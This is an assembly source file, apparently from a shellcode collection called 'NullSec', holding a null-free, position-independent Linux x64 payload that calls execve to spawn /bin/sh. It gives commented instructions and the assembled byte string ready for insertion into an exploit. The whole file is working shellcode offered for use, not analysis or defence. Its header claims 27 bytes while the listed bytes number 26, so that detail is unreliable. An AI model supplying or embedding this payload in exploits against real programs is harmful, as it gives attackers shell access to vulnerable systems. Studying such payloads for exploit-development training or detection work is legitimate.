; NullSec Shellcode - Linux x64 execve("/bin/sh")
; Null-free, position independent
; Size: 27 bytes

global _start

section .text

_start:
    ; Zero registers
    xor rsi, rsi            ; argv = NULL
    xor rdx, rdx            ; envp = NULL
    
    ; Push "/bin//sh" onto stack
    push rsi                ; null terminator
    mov rdi, 0x68732f2f6e69622f  ; "/bin//sh" in little endian
    push rdi
    
    ; Set up execve syscall
    mov rdi, rsp            ; rdi = pointer to "/bin//sh"
    push 59                 ; syscall number for execve
    pop rax
    syscall

; Assembled bytes:
; \x48\x31\xf6\x48\x31\xd2\x56\x48\xbf\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x57\x48\x89\xe7\x6a\x3b\x58\x0f\x05
